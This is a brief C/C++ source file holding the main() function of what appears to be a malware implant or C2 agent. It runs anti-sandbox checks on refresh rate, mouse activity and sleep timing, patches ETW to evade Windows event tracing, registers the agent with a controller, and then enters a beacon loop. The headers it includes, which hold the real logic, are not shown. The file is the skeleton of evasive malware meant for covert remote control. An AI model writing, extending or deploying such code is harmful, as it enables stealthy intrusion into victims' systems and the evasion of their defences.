#include "core/agent.h"
#include "core/AgentConfig.h"
#include "Utils/etw_patching.h"
#include "anti-sandbox/antisandbox.h"
int main() {
    if(IsSuspiciousRefreshRate()) return 1;
    if(MouseDetection()) return 1;
    if(SleepDetection()) return 1;
    etwpatching();
    AgentConfig cfg  = GetAgentConfig();
    TargetInfo  info = {};

    MyString id = RegisterAgent(info, cfg);
    if (id.empty()) return 1;

    BeaconLoop(cfg);
    return 0;
}